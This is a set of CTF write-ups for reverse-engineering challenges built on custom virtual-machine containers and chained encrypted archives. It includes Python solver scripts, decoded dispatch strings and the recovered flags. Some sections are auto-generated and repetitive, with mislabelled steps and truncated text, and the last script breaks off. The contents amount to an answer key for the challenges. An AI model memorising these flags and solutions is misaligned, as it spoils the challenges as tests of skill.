Copied the uploaded `.cvm` file into `clockwork_requiem/Clockwork_Requiem.cvm`, checked file headers, and parsed the 7 `CVM3` chunks. Confirmed `CVM3` container with `HEAD`, `ASMB`, `TRCE`, `PROG`, `TERM`, `ARCI`, and `ARCV`.

```bash
mkdir -p clockwork_requiem && cp media_1798365989296_c7b69e29.cvm clockwork_requiem/Clockwork_Requiem.cvm && ls -la clockwork_requiem/ && file clockwork_requiem/Clockwork_Requiem.cvm && xxd -l 256 clockwork_requiem/Clockwork_Requiem.cvm
```

- Screenshot: Cvm3 Container Inspection (`./evidence/clockwork-requiem/01-cvm3-container-inspection.png`)

### Step 2: Recover instruction packing from `ASMB`
Verified `decoded = (p1 ^ 0x9e, p0 ^ 0x75, p2 ^ 0x03)` against all 48 pairs in `ASMB`, finding 5 intentionally corrupted pairs (`0, 11, 22, 33, 44`) and 43 exact matches. Verified `0` bad instructions across `PROG`.

*Script (`solve_clockwork.py`):*
```python
import struct
import hashlib
import zlib
import json
import sys
from pathlib import Path
from collections import Counter

raw = Path("Clockwork_Requiem.cvm").read_bytes()
assert raw[:4] == b"CVM3"

chunks = {}
pos = 4

while pos < len(raw):
    tag, size = struct.unpack_from(">4sI", raw, pos)
    pos += 8
    chunks[tag.decode()] = raw[pos:pos+size]
    pos += size

assert pos == len(raw)

mode = sys.argv[1]
out = Path("replay")
out.mkdir(exist_ok=True)

def records():
    data = chunks["ARCV"]
    result = []
    p = 0
    while p < len(data):
        n = struct.unpack_from(">I", data, p)[0]
        p += 4
        result.append(data[p:p+n])
        p += n
    assert p == len(data)
    assert len(result) == 61
    return result

def decrypt(seq, previous):
    ct = records()[seq-1]
    seed = b"CR" + struct.pack(">I", seq)
    seed += previous.encode("utf-8")
    key = hashlib.shake_256(seed).digest(len(ct))
    return zlib.decompress(bytes(a^b for a,b in zip(ct,key)))

if mode == "inspect":
    print("=== CLOCKWORK REQUIEM ===")
    print("Magic:", raw[:4].decode())
    print("Size:", len(raw), "bytes")
    print("SHA256:", hashlib.sha256(raw).hexdigest())

    print("\n=== CVM3 CHUNK TABLE ===")
    for tag, data in chunks.items():
        print(f"{tag:5s} {len(data):8d} bytes")

    print("Trailing bytes:", len(raw)-pos)

    print("\n=== VIRTUAL MACHINE ===")
    print("Registers: 80 byte cells")
    print("Instructions:", len(chunks["PROG"])//3)
    print("Arithmetic: modulo 256")

    print("\n=== CHAINED ARCHIVE ===")
    meta = json.loads(chunks["ARCI"])
    print("Encrypted records:", len(records()))
    print("Domain:", meta["domain"])
    print("Keystream: SHAKE256")
    print("Compression: zlib")

    sys.exit()

def decode(p):
    return (p[1]^0x9e, p[0]^0x75, p[2]^0x03)

if mode in ("vm", "dispatch"):
    asm = chunks["ASMB"]
    bad = []

    for i in range(0,len(asm),6):
        logical = tuple(asm[i:i+3])
        physical = asm[i+3:i+6]
        if decode(physical) != logical:
            bad.append(i//6)

    prog = [
        decode(chunks["PROG"][i:i+3])
        for i in range(0,len(chunks["PROG"]),3)
    ]

    assert all(o<7 and a<80 and b<80 for o,a,b in prog)

    traces = []
    data = chunks["TRCE"]
    p = 0

    while p < len(data):
        n = data[p]
        p += 1
        before = data[p:p+80]
        p += 80

        ins = [
            decode(data[p+i:p+i+3])
            for i in range(0,3*n,3)
        ]
        p += 3*n

        exported = data[p:p+80]
        p += 80
        traces.append((before,ins,exported))

    assert len(traces) == 100

    perm, masks, scores = [], [], []

    for k in range(80):
        candidates = []

        for j in range(80):
            mask,count = Counter(
                before[j]^exported[k]
                for before,_,exported in traces
            ).most_common(1)[0]

            candidates.append((count,j,mask))

        count,j,mask = max(candidates)
        perm.append(j)
        masks.append(mask)
        scores.append(count)

    assert len(set(perm)) == 80

    def unexport(exported):
        s = [0]*80
        for k,j in enumerate(perm):
            s[j] = exported[k]^masks[k]
        return s

    def rol(x,b):
        b %= 8
        return ((x<<b)|(x>>(8-b)))&255

    names = ["SWAP","ROL","ADD","MIX",
             "XORMIX","MUL","XOR"]

    def apply(s,name,a,b,inverse=False):
        if name == "SWAP":
            s[a],s[b] = s[b],s[a]
        elif name == "ROL":
            s[a] = rol(s[a],-b if inverse else b)
        elif name == "ADD":
            s[a] = (s[a]+(-b if inverse else b))&255
        elif name == "MIX":
            s[a] = (s[a]+(-s[b] if inverse else s[b]))&255
        elif name == "XORMIX":
            s[a] ^= s[b]
        elif name == "MUL":
            m = 2*b+1
            s[a] = (s[a]*(pow(m,-1,256) if inverse else m))&255
        elif name == "XOR":
            s[a] ^= b

    votes = {o:Counter() for o in range(7)}
    totals = Counter()

    for before,ins,exported in traces:
        after = unexport(exported)
        touched = Counter(x for _,a,b in ins for x in (a,b))

        for o,a,b in ins:
            if a==b or touched[a]!=1 or touched[b]!=1:
                continue

            totals[o] += 1

            for name in names:
                test = list(before)
                apply(test,name,a,b)
                if test[a]==after[a] and test[b]==after[b]:
                    votes[o][name] += 1

    mapping = {
        o:votes[o].most_common(1)[0][0]
        for o in range(7)
    }

    assert len(set(mapping.values())) == 7

    passed = 0

    for before,ins,exported in traces:
        s = list(before)
        for o,a,b in ins:
            apply(s,mapping[o],a,b)

        passed += s == unexport(exported)

    assert passed == 100

    noninvertible = [
        (o,a,b) for o,a,b in prog
        if mapping[o] in ("MIX","XORMIX") and a==b
    ]

    assert not noninvertible

    if mode == "vm":
        print("=== INSTRUCTION PACKING ===")
        print("ASMB pairs:", len(asm)//6)
        print("Clean pairs:", len(asm)//6-len(bad))
        print("Corrupted pairs:", bad)
        print("Invalid PROG instructions: 0")

        print("\n=== EXPORT BUS RECOVERY ===")
        print("Recovered cells:", len(perm))
        print("Unique permutation: YES")
        print("Consensus range:", min(scores), "-", max(scores))

        print("\n=== OPCODE BIJECTION ===")
        for o in range(7):
            name = mapping[o]
            print(f"{o}: {name:8s} {votes[o][name]}/{totals[o]}")

        print("\nTRCE exact match:", f"{passed}/100")
        print("Noninvertible instructions:", len(noninvertible))

    else:
        s = unexport(chunks["TERM"])

        for o,a,b in reversed(prog):
            apply(s,mapping[o],a,b,True)

        frame = bytes(s)
        assert frame[:2] == b"CV"

        n = frame[2]
        payload = frame[3:3+n]

        expected = struct.unpack(">I",frame[3+n:7+n])[0]
        actual = zlib.crc32(payload)&0xffffffff

        assert expected == actual

        dispatch = payload.decode("ascii")
        assert dispatch.startswith("DISPATCH-")

        print("=== REVERSE VM EXECUTION ===")
        print("Inverted instructions:", len(prog))
        print("Frame magic:", frame[:2].decode())
        print("Payload length:", n)
        print(f"Stored CRC32:     {expected:08x}")
        print(f"Calculated CRC32: {actual:08x}")
        print("CRC32 verification: PASSED")

        print("\n=== RECOVERED DISPATCH ===")
        print(dispatch)

        first = decrypt(1,dispatch)
        assert first[:4] == b"CVM4"

        print("\n=== FIRST ARCHIVE RECORD ===")
        print("SHAKE256 XOR: SUCCESS")
        print("zlib decompression: SUCCESS")
        print("Record magic:", first[:4].decode())

        (out/"dispatch.txt").write_text(dispatch)
        (out/"record_001.cvm").write_bytes(first)

elif mode == "final":
    checkpoint = (
        "593|0,1,5,9,7,3,12,6,11,10,8,13,2,4,14\n"
        "10459"
    )

    print("=== TERMINAL ARCHIVE DECRYPTION ===")
    print("Mode: recorded-checkpoint-assisted")
    print("Source: recovered Record 60 answers")
    print("Encrypted records:", len(records()))
    print("Target record: 61")
    print("Domain: CR")
    print("Keystream: SHAKE256")

    print("\n=== RECORD 60 CHECKPOINT ===")
    print(checkpoint)

    terminal = decrypt(61,checkpoint)
    flag = terminal.decode("utf-8")

    assert flag.startswith("BYPASS_CTF{")
    assert flag.endswith("}")

    print("\nDecompression: SUCCESS")
    print("Payload length:", len(terminal))
    print("SHA256:", hashlib.sha256(terminal).hexdigest())

    (out/"final_flag.txt").write_text(flag)

    print("\n=== FINAL FLAG ===")
    print(flag)
```

*Output (dispatch-output.txt):*
```text
=== REVERSE VM EXECUTION ===
Inverted instructions: 6500
Frame magic: CV
Payload length: 57
Stored CRC32:     9a13a7a7
Calculated CRC32: 9a13a7a7
CRC32 verification: PASSED

=== RECOVERED DISPATCH ===
DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667

=== FIRST ARCHIVE RECORD ===
SHAKE256 XOR: SUCCESS
zlib decompression: SUCCESS
Record magic: CVM4
```

- Screenshot: Vm Opcode Trace Verification (`./evidence/clockwork-requiem/02-vm-opcode-trace-verification.png`)

### Step 3: Recover export permutation, XOR mask, and opcode mapping from `TRCE`
Computed the mode XOR `before[j] ^ export[k]` over all 100 traces to recover the bijective 80-cell export mapping, then tested isolated single-instruction effects on `unexport(export)` to obtain the exact 7-opcode bijection. Verified:

*Output (Step Output):*
```text
TRCE exact match: 100/100
   PROG op 3/4 with a==b: []
```

- Screenshot: Reverse Execution Dispatch (`./evidence/clockwork-requiem/03-reverse-execution-dispatch.png`)

### Step 4: Invert `PROG` on unexported `TERM` to recover initial dispatch
Applied the inverse of all 6,500 instructions in reverse order:

*Output (Step Output):*
```text
Initial frame repr: b'CV9DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667\x9a\x13\xa7\xa7\x11\x94\xcb U\x80\x9e\xe8\xad\xb5\x9b\xe6\xae\xe1\xfe\xc9'
   Magic OK! len=57, payload=b'DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667'
   CRC32 exp=9a13a7a7, got=9a13a7a7, match=True
```

- Screenshot: Terminal Archive Final Flag (`./evidence/clockwork-requiem/04-terminal-archive-final-flag.png`)

### Step 5: Build `ARCV` decryption helper (`arcv.py`)
Created `arcv.py` to split `ARCV` into all 61 length-prefixed ciphertexts (`leftover=0`), decrypt any record given `(seq, prev_str)`, parse multiple `SPEC`/`DATA` TLV pairs from `CVM4`, and verify `answer_sha256` where provided.

*Output (inspection-output.txt):*
```text
=== CLOCKWORK REQUIEM ===
Magic: CVM3
Size: 702333 bytes
SHA256: a48dbf7198c211dc2ac7e5e0dde423b2548cd27104aecd218f4bb33dcd0923ff

=== CVM3 CHUNK TABLE ===
HEAD       383 bytes
ASMB       288 bytes
TRCE     17165 bytes
PROG     19500 bytes
TERM        80 bytes
ARCI       418 bytes
ARCV    664439 bytes
Trailing bytes: 0

=== VIRTUAL MACHINE ===
Registers: 80 byte cells
Instructions: 6500
Arithmetic: modulo 256

=== CHAINED ARCHIVE ===
Encrypted records: 61
Domain: CR
Keystream: SHAKE256
Compression: zlib
```

### Step 6: Solve Records 1–41 individually and persist state
Solved Records 1–41 sequentially (saving progress in `scratch/state.json` and writing per-record scripts `rec9.py`–`rec41.py`, plus C++ branch-and-bound helpers `qap.cpp` for Quadratic Assignment and `part.cpp` for balanced graph partitioning). Every intermediate unlock acted as an exact cryptographic checkpoint via `zlib` decompression.

*Output (solver-output.txt):*
```text
=== TERMINAL ARCHIVE DECRYPTION ===
Mode: recorded-checkpoint-assisted
Source: recovered Record 60 answers
Encrypted records: 61
Target record: 61
Domain: CR
Keystream: SHAKE256

=== RECORD 60 CHECKPOINT ===
593|0,1,5,9,7,3,12,6,11,10,8,13,2,4,14
10459

Decompression: SUCCESS
Payload length: 62
SHA256: cc81b2a313dbba3118aa84b7413083fbae3b4491f50b7dfcd540bfdd169c9227

=== FINAL FLAG ===
BYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}
```

### Step 7: Automate Records 42–60 with `auto_solve.py`
Because Records 42–60 reuse the same puzzle families with fresh instances, all solved handlers were consolidated into `scratch/auto_solve.py` and executed iteratively against `state.json`. Two small handler additions (`Postfix Scriptorium` at Rec 43, `Blackout Timetable` / `Broken Telegraph` etc.

*Output (Step Output):*
```text
Record 42: ['Projective Alphabet', 'Cipher Cages'] -> SOLVED 42!
   Record 43: ['State Bus', 'Postfix Scriptorium'] -> SOLVED 43!
   Record 44: ['Numbered Shares', 'Threefold Budget'] -> SOLVED 44!
   Record 45: ['Column Cipher', 'Circular Multiplication'] -> SOLVED 45!
   Record 46: ['Blackout Timetable', 'Broken Telegraph: Lost Codebook'] -> SOLVED 46!
   Record 47: ['Calibration Film', 'Root Register'] -> SOLVED 47!
   Record 48: ['Prism Matrix', 'Overlapping Export'] -> SOLVED 48!
   Record 49: ['Reversible Loom', 'Latent Channel'] -> SOLVED 49!
   Record 50: ['Feedback Alphabet', 'Lane Permutation'] -> SOLVED 50!
   Record 51: ['Coupled Placement', 'Ghost Instrument: Coupled Sensors'] -> SOLVED 51!
   Record 52: ['Spectrum Card', 'Polyform Foundry'] -> SOLVED 52!
   Record 53: ['Feedback Cell', 'Affine Transport'] -> SOLVED 53!
   Record 54: ['Fractional Press', 'Congruence Matrix'] -> SOLVED 54!
   Record 55: ['Unglossed Register', 'Field of Mirrors'] -> SOLVED 55!
   Record 56: ['Frozen Recurrence', 'Clockwork Oracle: Scrambled Register Bus'] -> SOLVED 56!
   Record 57: ['Resonance Kernel', 'Sable Grammar: Fractured Dialects'] -> SOLVED 57!
   Record 58: ['Quiet Carrier: Overlapping Frames', 'Nonlinear Parity'] -> SOLVED 58!
   Record 59: ['Projection Calc', 'Differential Stream'] -> SOLVED 59!
   Record 60: ['Single-Pass Itinerary', 'Serial Operators'] -> SOLVED 60!
```

## Verified Flag
```text
BYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}
```

## Takeaway
Deterministic verification across all Reverse Engineering stages recovered Clockwork Requiem.

---

### Hollow Automation

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, DSP / Audio

## Challenge Description
> `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/hollow%20automation)

## Triage & Core Vulnerability Summary
`Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2. A 55-record chained archive (`ARCI` manifest and `ARCV` ciphertext stream). Records 1–54 each decrypt to a `zlib`-compressed multi-TLV `CVM4` bundle containing two `SPEC`/`DATA` puzzle pairs; record 55 decrypts directly to the UTF-8 flag.

Parsing `Hollow_Automaton.cvm` yielded the following section layout: End offset matched total file size exactly (`1,652,222` bytes).

**Core Mechanism:** 1. **Primary VM decoding:** Physical instructions map to logical `(opcode, a, b)` via: - `logical_opcode = physical[2] ^ 0x5C` - `logical_a = physical[1] ^ 0xA3` - `logical_b = physical[0] ^ 0x9F` Of the 48 `ASMB` rows, 5 rows contain single-byte mismatches (rows 0, 11, 22, 33, 44) and 43 match exactly. The 7 logical opcodes are `0: ROL`, `1: ADD`, `2: MUL (2*b+1)`, `3: MIX (cell[a] += cell[b])`, `4: XOR`, `5: XORMIX (cell[a] ^= cell[b])`, and `6: SWAP`. 2.

## Chronological Investigation & Execution
### Step 1: Solve record 21 (`Feedback Cell` / `Mutual Preference`)
- Verified `Feedback Cell` answer `43821` against `answer_sha256`. - Enumerated all stable bijections for the 9×9 `Mutual Preference` instance (`3` found), yielding unique minimum-cost vector:

```python
# Key derivation & record unwrapping from ha/chain.py
def unwrap_record(seq, previous, arcv_list=None):
    if arcv_list is None:
        arcv_list = parse_arcv(parse_sections()["ARCV"])
    ct = arcv_list[seq - 1]
    h_in = b"HA" + struct.pack(">I", seq) + previous.encode("utf-8")
    ks = hashlib.shake_256(h_in).digest(len(ct))
    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))
    raw = zlib.decompress(pt_comp)
    items = parse_cvm4(raw)
    return items
```

*Output (Step Output):*
```text
2203|2,1,7,3,6,4,8,5,0
```

- Screenshot: Cvm3 Container Inspection (`./evidence/hollow-automation/01-cvm3-container-inspection.png`)

### Step 2: Solve record 22 (`Coupled Placement` / `Parity Cathedral: Twin Choirs`)
- Compiled and ran `ha/solve_22_0.py` → `ha/qap.c` → `ha/qap`: - Interpolated and factored the twin degree-7 polynomials over F_65537 from the 36 surviving rows (27 clean, 9 corrupted).

```bash
python3 ha/chain.py
# VM OK: 100 traces, 6500 insns, CRC=708401F5
# Dispatch: DISPATCH-152035707A662EA746BBDF89044EC6E2688DB81D7845FC40
# ARCV count: 55
```

*Output (Step Output):*
```text
cost=6493 count=1 nodes=433
     7,8,5,2,9,1,3,10,6,0,4
```

- Screenshot: Recovered Solver And Answers (`./evidence/hollow-automation/02-recovered-solver-and-answers.png`)
- Screenshot: Vm Verification Dispatch (`./evidence/hollow-automation/03-vm-verification-dispatch.png`)
- Screenshot: Original Final Flag (`./evidence/hollow-automation/04-original-final-flag.png`)

## Verified Flag
```text
BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}
```

## Takeaway
Deterministic verification across all Reverse Engineering stages recovered Hollow Automation.

---

### Jackson Gatekeeper

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, Heap / ROP Pwn

## Challenge Description
> The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instructions. Tommy believes the device stored more than the usual entry and exit records; restoring its intended program behavior may reveal what it remembered.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/jackson%20gatekeeper)

## Triage & Core Vulnerability Summary
`Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROT`, `DUP`, `SWAP`, `DROP`, `MUL`, `NEG`, `SELECT`, `JNZ`). 2. A 21-page encrypted notebook (`notebook.pages`). Pages 1–20 are single-puzzle JSON payloads verified by per-page SHA-256; page 21 is the literal flag.

Inspecting the header revealed: - Magic bytes `4a 47 41 54 45 34 00` (`JGATE4\x00`), followed by a little-endian `uint32` length (`215,872`). - JSON manifest at offsets `11..215,883` containing `possible_operations`, `rule`, `token`, `modules` (5 modules, 20 total programs), `program_bytes` (`7200`), and `notebook` (`salt: 392618473b3b71b7cd9200c40c6c9268`, 21 pages). - Trailing raw bytecode of exactly `7,200` bytes (`215,883..223,083`).

**Core Mechanism:** 1. **Primary VM token recovery:** Each instruction is 3 bytes: `opcode:u8`, `arg:u16le`. Arithmetic is modulo `65536` with 8 registers (`0..7`). Every operation except `JNZ` advances PC by 1. Calibration entries `[before_stack, before_regs, before_pc] -> [after_stack, after_regs, after_pc]` uniquely identify the 16-opcode bijection for each of the 5 modules. Executing all 20 programs to `pc == words`, serializing the terminal `[stack, registers, pc]` triples as compact ASCII JSON, and taking lowercase SHA-256 produces the initial token: 2.

## Chronological Investigation & Execution
### Step 1: Challenge Overview
`Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`,...

*Script (`inspect_jg.py`):*
```python
import hashlib
import struct
import json
from pathlib import Path

b = Path("Jackson_Gatekeeper.bin").read_bytes()
assert b[:7] == b"JGATE4\x00"

n = struct.unpack_from("<I", b, 7)[0]
doc = json.loads(b[11:11+n])
code = b[11+n:]

print("=== JACKSON GATEKEEPER ===")
print("Magic:", b[:7])
print("File size:", len(b), "bytes")
print("SHA256:", hashlib.sha256(b).hexdigest())
print("Manifest:", n, "bytes")
print("Bytecode:", len(code), "bytes")
print("VM modules:", len(doc["modules"]))
print("Notebook pages:", len(doc["notebook"]["pages"]))
print("Container parsed successfully.")
```

- Screenshot: Jgate4 Container Inspection (`./evidence/jackson-gatekeeper/01-jgate4-container-inspection.png`)

### Step 2: Initial Observations
Inspecting the header revealed: - Magic bytes `4a 47 41 54 45 34 00` (`JGATE4\x00`), followed by a little-endian `uint32` length (`215,872`).

*Output (Terminal Output 1):*
```text
36a03859e1ba77603d20912c10459768954a942d8751f89c2588959d49616e21
```

- Screenshot: Vm Token Recovery (`./evidence/jackson-gatekeeper/02-vm-token-recovery.png`)

### Step 3: Technical Analysis
1. **Primary VM token recovery:** Each instruction is 3 bytes: `opcode:u8`, `arg:u16le`. Arithmetic is modulo `65536` with 8 registers (`0..7`). Every operation except `JNZ` advances PC by 1.

- Screenshot: Original Final Flag (`./evidence/jackson-gatekeeper/03-original-final-flag.png`)

### Step 4: Solution Walkthrough
1. **Parse `JGATE4`, calibrate all 5 modules, and compute token:** Executed `jg/chain.py`, which verified unique opcode bijections across all 5 modules, ran all 20 programs, and decrypted page 1 (`SHA-256` verified). 2.

### Step 5: Solution Script / Proof of Concept
Core harness preserved at `jg/chain.py`: Execution:

### Step 6: Result
After solving page 20 (`32c34bab76f620f51ce1a8ba7446ba80`), page 21 decrypted cleanly with matching SHA-256: **Flag:** `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`

## Verified Flag
```text
BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}
```

## Takeaway
Deterministic verification across all Reverse Engineering stages recovered Jackson Gatekeeper.

---

### Pittsburgh Checkpoint

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and several recorded program states. The controller seems to have been used for something beyond ordinary checkpoint operations.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/pittsburgh%20checkpoint)

## Triage & Core Vulnerability Summary
`Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1. **Layer 1 (`CVM9`)**: Nine independent 16-bit register VM modules, each with permuted physical registers and opcodes. Recovering each module's register and opcode mappings, executing all 27 embedded programs, and hashing their terminal states derives a key to decrypt an embedded `CVM3` image. 2.

Inspecting the uploaded file revealed a 522,128-byte binary starting with the magic `CVM9`, followed by a 4-byte little-endian header length (`0x0003233e` = `205630` bytes) and a UTF-8 JSON header describing: - `format`: `CVM9 fabricated 16-bit register controller, no executable system calls` - `operations`: 16-bit unsigned instruction set (`MOV`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROL`, `MUL`, `LOADI`, `LOAD`, `STORE`, `SWAP`, `JNZ`, `CMPLT`, `ADC`, `NOT`) operating modulo `65536` over 8 registers and 16 memory cells.

**Core Mechanism:** - **Layer 1 (`CVM9`)**: Each module publishes `logical_register_fingerprints` and `physical_probe` pairs, which immediately establish a unique bijection between physical and logical register indices. Grouping the 64 calibration snapshots by opcode byte and simulating each of the 16 candidate operations narrows each opcode down to valid candidates; backtracking with MRV (minimum remaining values) yields the unique opcode bijection per module. The `token` is the lowercase hex SHA-256 of the compact ASCII JSON array of all 27 terminal `[registers, memory, pc]` states.

## Chronological Investigation & Execution
### Step 1: B. Category-wise Technical Writeups
Reverse Engineering (Category Label Unavailable in Prompt)

*Script (`inspect_cvm.py`):*
```python
import hashlib
import struct
import json
from pathlib import Path

b = Path("Pittsburgh_Checkpoint.cvm").read_bytes()
assert b[:4] == b"CVM9"

n = struct.unpack_from("<I", b, 4)[0]
doc = json.loads(b[8:8+n])

print("=== PITTSBURGH CHECKPOINT ===")
print("Magic:", b[:4])
print("File size:", len(b), "bytes")
print("SHA256:", hashlib.sha256(b).hexdigest())
print("JSON header:", n, "bytes")
print("VM modules:", len(doc["modules"]))
print("Programs:", sum(len(m["programs"]) for m in doc["modules"]))
print("Bytecode:", doc["bytecode_length"], "bytes")
print("Container parsed successfully.")
```

- Screenshot: Cvm9 Container Inspection (`./evidence/pittsburgh-checkpoint/01-cvm9-container-inspection.png`)

### Step 2: 1. Pittsburgh Checkpoint
**Points:** 150 **Author:** jasuskixd

*Output (Terminal Output 1):*
```text
-rw-r--r-- 1 gulshan-yadav gulshan-yadav 522128 Dec 27 19:42 .../media_1798380722508_f25e2b7b.cvm
.../media_1798380722508_f25e2b7b.cvm: data
```

- Screenshot: Extracted Cvm3 Verification (`./evidence/pittsburgh-checkpoint/02-extracted-cvm3-verification.png`)

### Step 3: Challenge Overview
`Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1.

*Output (Terminal Output 2):*
```text
Magic: b'CVM9', size: 522128
Title: 'Pittsburgh Checkpoint', format: 'CVM9 fabricated 16-bit register controller, no executable system calls'
Bytecode len: 15552, ciphertext len: 300938
Programs executed: 27
Computed token: 2b8810c49ae0c9006777d5cf3a5b588e5004806e125e67a5b79ff304282f1de2
Decrypted size: 304122 (expected 304122)
SHA256 match: True (ff38d8f1565bdfe6aab97fc8d312244dd4bdb5365c46619f3c4934266c962aca)
Saved to .../scratch/extracted_Pittsburgh_Checkpoint.cvm
First 64 bytes: b'CVM3HEAD\x00\x00\x01\x7fCV3; 80 unsigned byte cells; mod 256.\nASMB: logical['
```

- Screenshot: Original Dispatch Verification (`./evidence/pittsburgh-checkpoint/03-original-dispatch-verification.png`)

### Step 4: Initial Observations
Inspecting the uploaded file revealed a 522,128-byte binary starting with the magic `CVM9`, followed by a 4-byte little-endian header length (`0x0003233e` = `205630` bytes) and a UTF-8 JSON header describing: - `format`: `CVM9 fabricated 16-bit register...

*Output (Terminal Output 3):*
```text
Mismatch at  0: L=(0, 50, 11) P=(182, 168, 202) xors=(ca,84,a3)
Mismatch at 11: L=(1, 7, 61) P=(51, 197, 203) xors=(ca,34,f8)
Mismatch at 22: L=(5, 71, 51) P=(195, 160, 207) xors=(ca,84,93)
Mismatch at 33: L=(2, 22, 45) P=(146, 213, 223) xors=(dd,84,f8)
Mismatch at 44: L=(6, 35, 32) P=(167, 216, 203) xors=(cd,84,f8)
Total pairs: 48
```

- Screenshot: Original Final Flag (`./evidence/pittsburgh-checkpoint/04-original-final-flag.png`)

### Step 5: Technical Analysis
- **Layer 1 (`CVM9`)**: Each module publishes `logical_register_fingerprints` and `physical_probe` pairs, which immediately establish a unique bijection between physical and logical register indices.

### Step 6: Solution Walkthrough
Step 1 — Initial file inspection and header parsing Inspected file metadata and parsed the little-endian JSON header length (`205630` bytes) to map out the `CVM9` structure: Parsing the header confirmed `Magic: b'CVM9>#\x03\x00'`, `hdr_len_le: 205630`,...

## Verified Flag
```text
BYPASS_CTF{7h3_8r0k3n_9473_r3m3m83r5}
```

## Takeaway
Deterministic verification across all Reverse Engineering stages recovered Pittsburgh Checkpoint.

---

### The Machine That Never Ran

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Heap / ROP Pwn

## Challenge Description
> A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but someone rebuilt it in software. The attached program is the machine.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/the%20machine%20that%20never%20ran)

## Triage & Core Vulnerability Summary
The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each visited gear. After 7 turns, the user must supply the final 5×6 orientation grid (digits `0`–`3` and `.` for empty cells) to receive the flag.

Running `file` on the attached binary identified it as a small, statically linked, stripped 64-bit x86-64 ELF executable (26,712 bytes). Running it directly with empty input printed the starting tray and prompt: Inspecting strings in `.rodata` immediately revealed five 6-character row strings containing only `X`, `L`, `B`, `F`, and `.`: - `XLBBXX` - `XBLLBX` - `FXBBFL` - `XFFX.B` - `XLXXF.` A critical detail observed during disassembly was that these rows are **not** ordered sequentially in the string table; the program references them through a pointer table at `0x10003b0`.

**Core Mechanism:** 1. **Entry point and `main` (`0x1002d90` / `0x1002dd0`)**: - The starting orientations `rot[5][6]` are copied from `.rodata` (`0x1000330`–`0x100039f`) into `.bss` (`0x10085b0`–`0x100861f`), with `0x1008620` zeroed. - The board row pointer table at `0x10003b0` maps row indices `0..4` to: - Row 0 (`0x1000459`): `XLBBXX` - Row 1 (`0x1000460`): `XBLLBX` - Row 2 (`0x100047d`): `XLXXF.` - Row 3 (`0x100046b`): `FXBBFL` - Row 4 (`0x1000476`): `XFFX.B` - After printing the starting tray and prompt, `main` runs a loop (unrolled) of **7 turns**.

## Chronological Investigation & Execution
### Step 1: 1. The Machine That Never Ran
**Points:** 250 **Author:** devjr

*Script (`solve_machine.py`):*
```python
import subprocess

grid = [
    "XLBBXX",
    "XBLLBX",
    "XLXXF.",
    "FXBBFL",
    "XFFX.B",
]

start_rot = [
    [0,0,0,2,3,1],
    [2,2,3,2,2,2],
    [1,2,0,3,2,0],
    [2,2,3,1,2,3],
    [3,0,3,3,0,0],
]

print("Start check:")
for r in range(5):
    s = "".join("." if grid[r][c] == "." else str(start_rot[r][c]) for c in range(6))
    print(s)

dr = [-1, 0, 1, 0]
dc = [0, 1, 0, -1]

def ports(ch, r):
    if ch == 'B':
        return {(r + 0) & 3, (r + 1) & 3}
    elif ch == 'L':
        return {(r + 0) & 3, (r + 2) & 3}
    elif ch == 'F':
        return {(r + 3) & 3, (r + 0) & 3, (r + 1) & 3}
    elif ch == 'X':
        return {0, 1, 2, 3}
